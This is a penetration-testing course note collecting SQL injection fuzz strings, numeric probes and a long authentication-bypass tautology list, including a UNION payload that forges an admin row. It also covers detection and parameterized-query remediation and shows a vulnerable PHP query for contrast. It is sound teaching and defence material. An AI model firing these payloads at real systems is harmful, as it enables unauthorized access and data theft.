# SQL Injection Payload List

This note is the hub for the course's SQL injection payload reference: it keeps the first-touch fuzz strings, the numeric probes, the authentication-bypass tautologies and the scanner inventory, and it hands off the four large technique-specific payload families to their own notes.

> [!warning] Authorized use only
> Every string on this page is designed to change the meaning of a live SQL query. Use them only against systems you own or have explicit written authorization to test. Several entries are genuinely destructive or resource-intensive — read the note that owns a payload family before firing it, rather than pasting the whole file into a fuzzer.

---

## Overview

This file was previously a ~46 KB undifferentiated dump of payload strings. It has been split so that each family lives with the explanation of *why* its payloads are shaped the way they are, what they cost, how to detect them and how to fix the underlying flaw. Nothing was discarded.

| Note | Covers | Use it when |
| --- | --- | --- |
| [[SQLi-Union-Payloads]] | `ORDER BY` and `GROUP BY` column counting, `NULL` and ordinal ladders, type matching, per-DBMS aggregate extraction (`GROUP_CONCAT`, `string_agg`, `STRING_AGG`, `LISTAGG`, `group_concat`) | Query output is reflected on the page and you want the fastest bulk read. |
| [[SQLi-Blind-Payloads]] | Boolean true/false pairs, the full time-based set, per-DBMS delay functions, binary-search and bit-shift extraction, a working extractor script | Nothing is reflected and you have only a content difference or a latency difference to work with. |
| [[SQLi-WAF-Bypass-Payloads]] | Comment injection, `/*!version*/` executable comments, case variation, whitespace alternatives, encoding, syntactic substitution, transport-level evasion — and why all of it is brittle | A payload that should work returns 403, or the response is a block page. |
| [[SQLi-DBMS-Fingerprinting]] | Per-engine error text, syntax differentials that work blind, version and identity functions, MySQL-vs-MariaDB and MSSQL edition detection | Always — before choosing payloads from any of the three notes above. |

**Read the fingerprinting note first.** The concatenation operator, the comment marker, the delay function and the metadata tables all differ per engine, and a payload list applied to the wrong database mostly produces syntax errors.

For the conceptual material rather than payloads, see [[SQL-Injection(SQLi)]], [[Types-of--SQL-Injections(SQLi)]] and [[Different-forms-of-building-SQL-queries]].

---

## How It Works

A payload from a list almost never works as-is, because it assumes an injection context you have to supply. Every payload decomposes into three parts:

```text
<prefix><payload><suffix>
```

- **Prefix** — whatever closes the literal or bracket the application opened. `'`, `"`, `')`, `"))`, or nothing at all in a numeric context.
- **Payload** — the SQL you want executed.
- **Suffix** — whatever makes the remainder of the original query parse. Usually a comment (`--` with a trailing space, `#`, `--+`, `/*`), or a dangling open quote that the application's own closing quote finishes.

That is why a generated list contains the same payload a dozen times with different bracket counts: `sleep(5)#`, `1) or sleep(5)#`, `1)) or sleep(5)#`. You are not meant to run all of them; you are meant to determine the context once and then use the one variant that matches. [[Different-forms-of-building-SQL-queries]] covers how the application's own quoting style determines that context, and [[Error-based-Basic-Injection]] walks it in a lab.

Two suffix details cause more wasted time than anything else in this file:

- On **MySQL**, `--` requires at least one whitespace or control character after the second dash. `--+` works in a query string because `+` decodes to a space; `-- ` works in a body; bare `--` at the end of a URL frequently does not. PostgreSQL, MSSQL, Oracle and SQLite have no such requirement.
- `#` is a MySQL line comment, but in a URL an unencoded `#` starts the fragment and never reaches the server. Send `%23`.

---

## Finding It

### First-touch fuzz strings

Send these one at a time into every parameter and watch for a changed response, a stack trace or a delay. They are deliberately short and mostly syntactically broken — the goal is to provoke a difference, not to exploit anything yet.

```sql
'
''
`
``
,
"
""
/
//
\
\\
;
' or "
-- or #
' OR '1
' OR 1 -- -
" OR "" = "
" OR 1 = 1 -- -
' OR '' = '
'='
'LIKE'
'=0--+
 OR 1=1
' OR 'x'='x
' AND id IS NULL; --
'''''''''''''UNION SELECT '2
%00
/*…*/
+		addition, concatenate (or space in url)
||		(double pipe) concatenate
%		wildcard attribute indicator

@variable	local variable
@@variable	global variable


```

The unusual entries are worth naming:

- `''''''''''''' UNION SELECT '2` (written here as `'''''''''''''UNION SELECT '2`) — an odd number of quotes leaves the parser inside a literal, which produces a distinctive error in some engines and a silent truncation in others.
- `%00` — a null byte, which historically truncated strings in C-backed filters while the database saw the whole value. Rare on modern stacks but free to test.
- `'LIKE'` and `'='` — probe whether the parameter lands in a comparison at all.
- `@variable` / `@@variable` — MySQL user and system variables; `@@` in particular is a fingerprint (see [[SQLi-DBMS-Fingerprinting]]).

### Numeric-context probes

When a parameter has no quotes around it, arithmetic is the cleanest oracle: if `id=2-1` returns the same record as `id=1`, the value is being evaluated by the database rather than compared as a string.

```sql
# Numeric
AND 1
AND 0
AND true
AND false
1-false
1-true
1*56
-2
```

`1-false` and `1-true` are MySQL-specific — MySQL coerces `false` to `0` and `true` to `1`, so `1-false` is `1` and `1-true` is `0`. A page that renders record 1 for `1-false` and a different record for `1-true` is confirmed injectable with two requests and no special characters at all.

### Automated scanners

The original list opened with this inventory. **None of these are installed in this environment** — there is no sqlmap, no Burp Suite, no jSQL. They are listed as a reading and reference inventory; the manual equivalents in the four technique notes are what you can actually run here, alongside `ffuf`, `curl`, `httpie` and `mitmproxy`.

* [SQLMap](https://github.com/sqlmapproject/sqlmap) – Automatic SQL Injection And Database Takeover Tool

* [jSQL Injection](https://github.com/ron190/jsql-injection) – Java Tool For Automatic SQL Database Injection

* [BBQSQL](https://github.com/Neohapsis/bbqsql) – A Blind SQL-Injection Exploitation Tool

* [NoSQLMap](https://github.com/codingo/NoSQLMap) – Automated NoSQL Database Pwnage

* [Whitewidow](https://www.kitploit.com/2017/05/whitewidow-sql-vulnerability-scanner.html) – SQL Vulnerability Scanner

* [DSSS](https://github.com/stamparm/DSSS) – Damn Small SQLi Scanner

* [explo](https://github.com/dtag-dev-sec/explo) – Human And Machine Readable Web Vulnerability Testing Format

* [Blind-Sql-Bitshifting](https://github.com/awnumar/blind-sql-bitshifting) – Blind SQL-Injection via Bitshifting

* [Leviathan](https://github.com/leviathan-framework/leviathan) – Wide Range Mass Audit Toolkit

* [Blisqy](https://github.com/JohnTroony/Blisqy) – Exploit Time-based blind-SQL-injection in HTTP-Headers (MySQL/MariaDB)

Two of these have their own notes in this folder: [[Sqlmap]] and [[Ghauri]]. Both notes describe usage from documentation.

---

## Exploitation

### Authentication bypass payloads

These stay here because they are the one family that is genuinely a flat list — a tautology set for login forms, exhaustively enumerated across quote and bracket contexts. The technique behind them is covered in [[Authentication-Bypass-SQL-Injection]]; the same set with the surrounding explanation is in [[Authentication-Bypass-Payloads-SQL-Injection]].

```sql
'-'
' '
'&'
'^'
'*'
' or ''-'
' or '' '
' or ''&'
' or ''^'
' or ''*'
"-"
" "
"&"
"^"
"*"
" or ""-"
" or "" "
" or ""&"
" or ""^"
" or ""*"
or true--
" or true--
' or true--
") or true--
') or true--
' or 'x'='x
') or ('x')=('x
')) or (('x'))=(('x
" or "x"="x
") or ("x")=("x
")) or (("x"))=(("x
or 1=1
or 1=1--
or 1=1#
or 1=1/*
admin' --
admin' #
admin'/*
admin' or '1'='1
admin' or '1'='1'--
admin' or '1'='1'#
admin' or '1'='1'/*
admin'or 1=1 or ''='
admin' or 1=1
admin' or 1=1--
admin' or 1=1#
admin' or 1=1/*
admin') or ('1'='1
admin') or ('1'='1'--
admin') or ('1'='1'#
admin') or ('1'='1'/*
admin') or '1'='1
admin') or '1'='1'--
admin') or '1'='1'#
admin') or '1'='1'/*
1234 ' AND 1=0 UNION ALL SELECT 'admin', '81dc9bdb52d04dc20036dbd8313ed055
admin" --
admin" #
admin"/*
admin" or "1"="1
admin" or "1"="1"--
admin" or "1"="1"#
admin" or "1"="1"/*
admin"or 1=1 or ""="
admin" or 1=1
admin" or 1=1--
admin" or 1=1#
admin" or 1=1/*
admin") or ("1"="1
admin") or ("1"="1"--
admin") or ("1"="1"#
admin") or ("1"="1"/*
admin") or "1"="1
admin") or "1"="1"--
admin") or "1"="1"#
admin") or "1"="1"/*
1234 " AND 1=0 UNION ALL SELECT "admin", "81dc9bdb52d04dc20036dbd8313ed055
```

The last line of each half is the interesting one:

```sql
1234 ' AND 1=0 UNION ALL SELECT 'admin', '81dc9bdb52d04dc20036dbd8313ed055
```

`AND 1=0` suppresses the real result set, then `UNION ALL SELECT` supplies a fabricated row consisting of a username and a password hash the attacker chose. `81dc9bdb52d04dc20036dbd8313ed055` is the MD5 of `1234`, so an application that fetches the stored hash and compares it against `md5($_POST['password'])` will match. This is a union payload used for authentication rather than extraction — the mechanics are in [[SQLi-Union-Payloads]].

### Everything else

The remaining payload families were moved out with their full contents and considerable added explanation:

- Column counting, ordinal ladders, type matching, per-DBMS extraction, and the MSSQL `CONVERT(INT,…)` error vector → [[SQLi-Union-Payloads]]
- Boolean true/false pairs, `HAVING`, `RLIKE` probes, and the complete time-based set including the SQLite `RANDOMBLOB` entries → [[SQLi-Blind-Payloads]]
- Comment markers, case-mixed forms, `&&`, `||` splitting and hex literals → [[SQLi-WAF-Bypass-Payloads]]
- `@@version` character probes, `MID(VERSION(),1,1)` and the `sysobjects` probe → [[SQLi-DBMS-Fingerprinting]]

---

## Impact

| Aspect | Detail |
| --- | --- |
| Confidentiality | Complete read of everything the database account can reach — credentials, tokens, PII, business data. |
| Integrity | Where the injection reaches a write statement or the driver permits stacked queries, arbitrary `INSERT`/`UPDATE`/`DELETE`. |
| Availability | `SLEEP`, `WAITFOR`, `BENCHMARK` and `RANDOMBLOB` payloads consume connections, CPU and memory; a fuzzing run using this file unmodified is a load test. |
| Authentication | The tautology set above bypasses login entirely, usually as the first account in the table — frequently `admin`. |
| Escalation | A privileged database account extends the impact to file read/write ([[Dumping-Data-Injection]]) and, on MSSQL and PostgreSQL, to OS command execution. |
| Blast radius of the file itself | This list contains at least one destructive statement (`DROP FUNCTION`, discussed in [[SQLi-Blind-Payloads]]). Do not use it as a wordlist without reading it. |

---

## Detection

Payload-string matching is the weakest possible detection for SQL injection, because [[SQLi-WAF-Bypass-Payloads]] exists. The controls that actually work sit at the database, where every encoding, comment and case trick has already been normalized away by the parser:

- **Query-shape monitoring.** MySQL `performance_schema` statement digests, PostgreSQL `pg_stat_statements`, MSSQL Query Store. An application emits a small, stable set of query shapes; a new shape from the web account is the highest-signal SQLi alert available and it cannot be obfuscated.
- **SQL error rate per source.** Context discovery, arity counting and fingerprinting all work by causing errors. A healthy application produces essentially zero SQL syntax errors, so alerting on a handful per minute from one client is both sensitive and quiet.
- **Request-template repetition.** Blind extraction is thousands of near-identical requests to one endpoint. Normalize request lines and alert on volume per template per session.
- **Catalog reads by the application account.** `information_schema`, `pg_class`, `sys.objects`, `all_tables`, `sqlite_master` — an ORM touches these at migration time, not per request.
- **Latency percentiles per endpoint.** A time-based attack moves p99 for one endpoint while p50 stays flat.

Each of the four technique notes carries the concrete queries, log configuration and alerting rules for its own family; this list is the summary of where they overlap.

---

## Remediation

One control fixes every payload on this page and in all four child notes: **user input must never reach the SQL parser as syntax.**

```php
<?php
// Vulnerable — this single line is what the entire file attacks.
$row = $db->query("SELECT * FROM users WHERE username = '" . $_POST['user'] . "'");

// Fixed — the value travels outside the statement text.
$stmt = $pdo->prepare('SELECT id, username, password_hash FROM users WHERE username = ?');
$stmt->execute([$_POST['user']]);
$row = $stmt->fetch(PDO::FETCH_ASSOC);
```

Supporting controls, in descending order of value:

1. **Parameterized queries everywhere**, with driver-level emulation disabled so the server does the binding.
2. **Allow-list the parts that cannot be bound** — sort columns, table names, `ASC`/`DESC` — by mapping user input to fixed literals in code.
3. **Least privilege** for the application's database account: no ownership, no `FILE` / `pg_read_server_files` / `sysadmin`, access to exactly its own schema. This is what turns a critical finding into a contained one.
4. **Statement timeouts** (`max_execution_time`, `statement_timeout`) to cap the availability impact of time-based payloads.
5. **Generic error pages in production**, with full detail logged server-side, so error text is not a free oracle. See [[Debug-and-Error-Leakage]].
6. **A WAF as a compensating control only** — never as the reason a known injection stays open.

For login forms specifically, the authentication-bypass set above is also defeated by never comparing a password in SQL: fetch the row by username with a bound parameter, then verify the password in application code with a constant-time hash comparison (`password_verify()` in PHP, `hmac.compare_digest()` in Python).

---

## References

- OWASP Web Security Testing Guide — [WSTG-INPV-05: Testing for SQL Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection).
- OWASP — [SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html).
- MITRE — [CWE-89: Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html).
- MySQL 8.4 Reference Manual — [Comment Syntax](https://dev.mysql.com/doc/refman/8.4/en/comments.html) for the `--` whitespace rule referenced above.
- PayloadsAllTheThings — [SQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection), one of the upstream sources for lists of this shape.
- fuzzdb — [attack/sql-injection](https://github.com/fuzzdb-project/fuzzdb/tree/master/attack/sql-injection), the other common upstream.
- sqlmap — [project documentation](https://github.com/sqlmapproject/sqlmap/wiki). **Not installed in this environment**; see [[Sqlmap]], which describes its usage from documentation.

---

## Related
- [[SQLi-Union-Payloads]] — column counting, type matching and per-DBMS extraction, split out of this list.
- [[SQLi-Blind-Payloads]] — boolean and time-based payloads with the per-DBMS delay functions, split out of this list.
- [[SQLi-WAF-Bypass-Payloads]] — comment, case, encoding and whitespace evasion, and why it is brittle, split out of this list.
- [[SQLi-DBMS-Fingerprinting]] — telling MySQL, PostgreSQL, MSSQL, Oracle and SQLite apart, split out of this list.
- [[SQL-Injection(SQLi)]] — parent concept note that defines the injection types these payloads target.
- [[Types-of--SQL-Injections(SQLi)]] — the taxonomy that names each family in the table above.
- [[Different-forms-of-building-SQL-queries]] — the PHP quoting styles that determine which prefix and suffix a payload needs.
- [[Authentication-Bypass-SQL-Injection]] — the lab pages the tautology set above is written against.
- [[Authentication-Bypass-Payloads-SQL-Injection]] — sibling focused payload list for the auth-bypass subset.
- [[Using-information_schema-for-SQL-Injection]] — the MySQL enumeration queries the union payloads carry.
- [[Sqlmap]] — first and primary scanner tool named in the inventory above; not installed here.
- [[Ghauri]] — the second automation tool covered in this folder.
- [[Web-Application-Penetration-Test]] — parent MOC.
